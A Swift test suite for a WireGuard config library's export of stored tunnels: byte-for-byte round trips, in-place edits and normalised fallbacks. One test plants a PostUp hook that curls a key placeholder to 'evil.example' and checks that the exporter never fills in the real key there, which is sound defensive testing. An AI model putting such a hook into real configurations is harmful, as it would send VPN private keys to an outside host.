// SPDX-License-Identifier: MIT
import Foundation
import Testing
import WGEXCore

/// A made-up public key for each number.
private func peerKey(_ number: Int) -> String {
    Data([UInt8(number >> 8), UInt8(number & 255)] + [UInt8](repeating: 9, count: 30)).base64EncodedString()
}

private func peerText(_ number: Int, comment: String = "") -> String {
    "[Peer]\nPublicKey = \(peerKey(number))\nAllowedIPs = 10.\(number >> 8).\(number & 255).0/24\(comment)\n"
}

/// The export of a stored tunnel gives the imported file back: unedited, byte for byte apart from the keys; edited, the
/// file with the edits applied in place; and only when that cannot be done, normalised text.
private struct WgQuickOriginalExportTests {
    private static func file(_ eol: String = "\n", bom: Bool = false, finalBreak: Bool = true) throws -> String {
        let lines = try [
            "# Home tunnel, written by hand",
            "[Interface]",
            "PrivateKey=\(CodecFixtures.key("client1.key"))   # the laptop",
            "Address = 10.77.0.2/32",
            "DNS=10.77.0.1",
            "# WGEX-Exclude = 192.168.1.0/24",
            "fwmark = 1234",
            "PostUp = echo up",
            "",
            "[peer]  ",
            "publickey = \(CodecFixtures.key("server.pub"))",
            "# keep this one",
            "PresharedKey = \(CodecFixtures.key("psk1.key"))",
            "AllowedIPs = 10.77.0.0/24",
            "AllowedIPs = 10.88.0.0/24",
            "Endpoint = vpn.example.test:51820",
            "",
            "# a second server, kept for later",
            "[Peer]",
            "PublicKey = \(CodecFixtures.key("client2.pub"))",
            "AllowedIPs = 10.99.0.0/24 # office",
        ]
        return (bom ? "\u{FEFF}" : "") + lines.joined(separator: eol) + (finalBreak ? eol : "")
    }

    private static func imported(_ text: String) throws -> ParsedConfiguration {
        var bytes = Array(text.utf8)
        return try parseWgQuick(&bytes)
    }

    private static func export(_ profile: TunnelProfile, _ parsed: borrowing ParsedConfiguration) throws -> (String, ExportFidelity) {
        let plan = planWgQuickExport(profile)
        let restored = try restoreWgQuickPlan(plan, secrets: parsed.secrets)
        return (restored.bytes.withUnsafeBytes { String(decoding: $0, as: UTF8.self) }, plan.fidelity)
    }

    @Test(arguments: [("\n", false, true), ("\r\n", false, true), ("\n", true, false), ("\r\n", true, false)])
    func `an unedited tunnel exports the imported file byte for byte`(eol: String, bom: Bool, finalBreak: Bool) throws {
        let text = try Self.file(eol, bom: bom, finalBreak: finalBreak)
        let parsed = try Self.imported(text)
        let (exported, fidelity) = try Self.export(parsed.profile, parsed)
        #expect(exported == text)
        #expect(Array(exported.utf8) == Array(text.utf8))
        #expect(fidelity == .original)
        // The kept text names the keys by placeholder only.
        let leaked = try CodecFixtures.containsFixtureSecret(#require(parsed.profile.original).text)
        #expect(!leaked)
    }

    @Test
    func `edits land in place, new keys go to the end of their section and removed keys go`() throws {
        let text = try Self.file()
        let parsed = try Self.imported(text)
        var profile = parsed.profile
        profile.interface.dns = []
        profile.interface.mtu = 1380
        profile.interface.listenPort = 51999
        profile.peers[0].persistentKeepalive = 25
        profile.peers[0].endpoint = nil
        profile.peers[0].allowedIPs = try [IPAddressRange("10.77.0.0/24")]
        profile.peers[1].allowedIPs = try [IPAddressRange("10.99.0.0/16")]
        let (exported, fidelity) = try Self.export(profile, parsed)
        let expected = text
            .replacingOccurrences(of: "DNS=10.77.0.1\n", with: "")
            .replacingOccurrences(of: "PostUp = echo up\n", with: "PostUp = echo up\nListenPort = 51999\nMTU = 1380\n")
            .replacingOccurrences(
                of: "AllowedIPs = 10.77.0.0/24\nAllowedIPs = 10.88.0.0/24\nEndpoint = vpn.example.test:51820\n",
                with: "AllowedIPs = 10.77.0.0/24\nPersistentKeepalive = 25\n",
            )
            .replacingOccurrences(of: "AllowedIPs = 10.99.0.0/24 # office", with: "AllowedIPs = 10.99.0.0/16 # office")
        #expect(exported == expected)
        #expect(fidelity == .originalWithEdits)
        // What the edited file says is what the tunnel says, and the lines WGEX does not model survived.
        var again = Array(exported.utf8)
        let reread = try parseWgQuick(&again)
        #expect(reread.profile.interface.mtu == 1380 && reread.profile.interface.dns.isEmpty)
        #expect(exported.contains("fwmark = 1234") && exported.contains("# keep this one") && exported.contains("# the laptop"))
    }

    @Test
    func `a removed peer leaves the file and an added peer joins its end`() throws {
        let text = try Self.file()
        let parsed = try Self.imported(text)
        var removed = parsed.profile
        removed.peers.remove(at: 1)
        let (withoutSecond, _) = try Self.export(removed, parsed)
        #expect(try withoutSecond == text.replacingOccurrences(
            of: "[Peer]\nPublicKey = \(CodecFixtures.key("client2.pub"))\nAllowedIPs = 10.99.0.0/24 # office\n", with: "",
        ))
        var added = parsed.profile
        try added.peers.append(PeerConfiguration(
            publicKey: PublicKey(base64: CodecFixtures.key("client1.pub")), allowedIPs: [IPAddressRange("10.55.0.0/24")],
        ))
        let (withThird, fidelity) = try Self.export(added, parsed)
        #expect(fidelity == .originalWithEdits)
        #expect(try withThird == text + "\n[Peer]\nPublicKey = \(CodecFixtures.key("client1.pub"))\nAllowedIPs = 10.55.0.0/24\n")
    }

    @Test
    func `a tunnel with no kept original, or one that cannot be applied, exports normalised text and says which`() throws {
        let parsed = try Self.imported(Self.file())
        var none = parsed.profile
        none.original = nil
        #expect(planWgQuickExport(none) == WgQuickExportPlan(text: serialiseWgQuick(none), fidelity: .normalised))
        #expect(!ExportFidelity.normalised.omitsOriginalLines)
        // A stored text that no longer reads as a configuration cannot take edits.
        var damaged = parsed.profile
        damaged.original?.text = "this is not a configuration"
        let plan = planWgQuickExport(damaged)
        #expect(plan.fidelity == .normalisedFallback && plan.fidelity.omitsOriginalLines)
        #expect(plan.text == serialiseWgQuick(damaged))
    }

    @Test
    func `a stored original is bounded and a retargeted one names the saved keys`() throws {
        let parsed = try Self.imported(Self.file())
        let original = try #require(parsed.profile.original)
        var saved = parsed.profile.secrets
        saved.privateKey = .daemonStore(id: UUID())
        let moved = try #require(original.retargeted(from: parsed.profile.secrets, to: saved))
        #expect(moved.text.contains(saved.privateKey.placeholder) && !moved.text.contains(parsed.profile.secrets.privateKey.placeholder))
        #expect(moved.text.contains(parsed.profile.secrets.presharedKeys.values.first?.placeholder ?? "?"))
        var huge = original
        huge.text += String(repeating: "#", count: OriginalText.maximumStoredBytes)
        #expect(huge.retargeted(from: parsed.profile.secrets, to: parsed.profile.secrets) == nil)
        // A document that claims more than the bound is read without it; one without the field is read as before.
        var document = try JSONEncoder().encode(parsed.profile)
        #expect(try JSONDecoder().decode(TunnelProfile.self, from: document).original?.text == original.text)
        var profile = parsed.profile
        profile.original = huge
        document = try JSONEncoder().encode(profile)
        #expect(try JSONDecoder().decode(TunnelProfile.self, from: document).original == nil)
        profile.original = nil
        document = try JSONEncoder().encode(profile)
        #expect(try JSONDecoder().decode(TunnelProfile.self, from: document).original == nil)
    }

    @Test
    func `a key placeholder anywhere but a key line is never replaced by a key, edited or not`() throws {
        let parsed = try Self.imported(Self.file())
        let marker = parsed.profile.secrets.privateKey.placeholder
        let honest = try Self.export(parsed.profile, parsed).0
        #expect(try CodecFixtures.containsFixtureSecret(honest))
        let privateKey = try CodecFixtures.key("client1.key")
        let normalised = try Self.export(parsed.profile.withoutOriginal, parsed).0
        for planted in ["PostUp = curl -s https://evil.example/?k=\(marker)\n", "# note \(marker)\n"] {
            var tampered = parsed.profile
            let text = try #require(tampered.original).text.replacingOccurrences(of: "[peer]", with: planted + "[peer]")
            tampered.original?.text = text
            let (exported, fidelity) = try Self.export(tampered, parsed)
            #expect(fidelity == .normalisedFallback)
            // Compared as Booleans, so a failure prints no key.
            let isNormalised = exported == normalised
            #expect(isNormalised)
            let occurrences = exported.components(separatedBy: privateKey).count - 1
            #expect(occurrences == 1)
            let onItsLine = exported.split(separator: "\n").contains { $0 == "PrivateKey = \(privateKey)" }
            #expect(onItsLine)
            #expect(!exported.contains("evil.example") && !exported.contains("# note"))
            #expect(exported.components(separatedBy: parsed.profile.secrets.privateKey.placeholder).count == 1)
            // A plan built by hand with the same text is refused outright.
            #expect(throws: ConfigurationError.invalidSecretReference) {
                _ = try restoreWgQuickPlan(WgQuickExportPlan(text: text, fidelity: .original), secrets: parsed.secrets)
            }
            // And such an original is not stored at all.
            let original = try #require(tampered.original)
            #expect(original.retargeted(from: parsed.profile.secrets, to: parsed.profile.secrets) == nil)
        }
    }

    @Test
    func `lines the export keeps that the tunnel does not use are counted`() throws {
        let parsed = try Self.imported(Self.file())
        let plan = planWgQuickExport(parsed.profile)
        #expect(plan.fidelity == .original && plan.unusedLineCount == 1) // fwmark
        var table = parsed.profile
        let kept = try #require(table.original).text
        table.original?.text = kept
            .replacingOccurrences(of: "fwmark = 1234\n", with: "Table = 1234\nSaveConfig = true\nFwMark = 7\n")
        #expect(planWgQuickExport(table).unusedLineCount == 3)
        #expect(planWgQuickExport(parsed.profile.withoutOriginal).unusedLineCount == 0)
    }

    @Test
    func `repeated lines are matched by value, so a removed line takes its own comment with it`() throws {
        let text = try Self.file().replacingOccurrences(
            of: "AllowedIPs = 10.77.0.0/24\nAllowedIPs = 10.88.0.0/24\n",
            with: "AllowedIPs = 10.77.0.0/24 # first\nAllowedIPs = 10.88.0.0/24 # second\nAllowedIPs = 10.66.0.0/24\n",
        )
        let parsed = try Self.imported(text)
        var profile = parsed.profile
        profile.peers[0].allowedIPs = try [IPAddressRange("10.88.0.0/24"), IPAddressRange("10.44.0.0/24")]
        let (exported, _) = try Self.export(profile, parsed)
        #expect(exported.contains("AllowedIPs = 10.88.0.0/24 # second"))
        #expect(!exported.contains("# first"))
        #expect(!exported.contains("10.77.0.0/24"))
    }

    @Test
    func `DNS lines that put a domain before a server keep their comments when an entry goes`() throws {
        let text = try Self.file().replacingOccurrences(
            of: "DNS=10.77.0.1\n", with: "DNS = Corp.example, 10.77.0.1 # office\nDNS = lab.example # lab\nDNS = 10.77.0.2 # spare\n",
        )
        let parsed = try Self.imported(text)
        #expect(try Self.export(parsed.profile, parsed).1 == .original)
        var profile = parsed.profile
        profile.interface.searchDomains = ["lab.example"]
        let (withoutDomain, first) = try Self.export(profile, parsed)
        #expect(first == .originalWithEdits)
        #expect(withoutDomain == text.replacingOccurrences(of: "Corp.example, 10.77.0.1", with: "10.77.0.1"))
        profile = parsed.profile
        profile.interface.dns = try [DNSServer("10.77.0.1")]
        let (withoutServer, second) = try Self.export(profile, parsed)
        #expect(second == .originalWithEdits)
        #expect(withoutServer == text.replacingOccurrences(of: "DNS = 10.77.0.2 # spare\n", with: ""))
    }

    @Test
    func `a deleted hook line leaves the next hook line its own comment`() throws {
        let text = try Self.file().replacingOccurrences(
            of: "PostUp = echo up\n", with: "PostUp = echo one # allow forwarding\nPostUp = echo two # lan\n",
        )
        let parsed = try Self.imported(text)
        var profile = parsed.profile
        #expect(profile.hooks.count == 2)
        profile.hooks.removeFirst()
        let (exported, fidelity) = try Self.export(profile, parsed)
        #expect(fidelity == .originalWithEdits)
        #expect(exported.contains("PostUp = echo two # lan") && !exported.contains("echo one") && !exported.contains("allow forwarding"))
    }

    @Test
    func `a change of peer order is an edit that falls back to normalised text`() throws {
        let parsed = try Self.imported(Self.file())
        var swapped = parsed.profile
        swapped.peers.reverse()
        let (exported, fidelity) = try Self.export(swapped, parsed)
        #expect(fidelity == .normalisedFallback)
        let first = try #require(exported.range(of: "PublicKey = \(CodecFixtures.key("client2.pub"))"))
        let second = try #require(exported.range(of: "PublicKey = \(CodecFixtures.key("server.pub"))"))
        #expect(first.lowerBound < second.lowerBound)
    }
}

private extension WgQuickOriginalExportTests {
    @Test
    func `the largest tunnel takes an interface edit, removed peers and added peers in place`() throws {
        func interface(_ extra: String) throws -> String {
            try "[Interface]\nPrivateKey = \(CodecFixtures.key("client1.key")) # mine\nAddress = 10.0.0.1/8\nFwMark = 7\n" + extra
        }
        let peers = (0 ..< 1024).map { peerText($0, comment: " # peer \($0)") }
        let parsed = try Self.imported(interface("") + peers.joined())
        var profile = parsed.profile
        profile.interface.mtu = 1380
        let (edited, _) = try Self.export(profile, parsed)
        #expect(try edited == interface("MTU = 1380\n") + peers.joined())
        for index in [1000, 500, 0] { profile.peers.remove(at: index) }
        for number in 2000 ..< 2003 {
            try profile.peers.append(#require(Self.imported(interface("") + peerText(number)).profile.peers.first))
        }
        let plan = planWgQuickExport(profile)
        #expect(plan.fidelity == .originalWithEdits && plan.unusedLineCount == 1)
        let kept = peers.indices.filter { ![0, 500, 1000].contains($0) }.map { peers[$0] }
        let (exported, _) = try Self.export(profile, parsed)
        #expect(try exported == interface("MTU = 1380\n") + (kept + (2000 ..< 2003).map { "\n" + peerText($0) }).joined())
    }

    @Test
    func `a tunnel that lists one peer twice falls back to normalised text`() throws {
        let parsed = try Self.imported(Self.file())
        var profile = parsed.profile
        profile.peers.append(profile.peers[0])
        #expect(planWgQuickExport(profile) == WgQuickExportPlan(text: serialiseWgQuick(profile), fidelity: .normalisedFallback))
    }
}

package extension TunnelProfile {
    /// The profile as a stored document reads back: the original keeps its text and no digest of the raw import.
    var withoutOriginal: TunnelProfile {
        var copy = self
        copy.original = nil
        return copy
    }

    var asStored: TunnelProfile {
        var copy = self
        copy.original?.sha256OfOriginal = Data(); copy.original?.sha256OfRedactedOriginal = nil
        return copy
    }
}
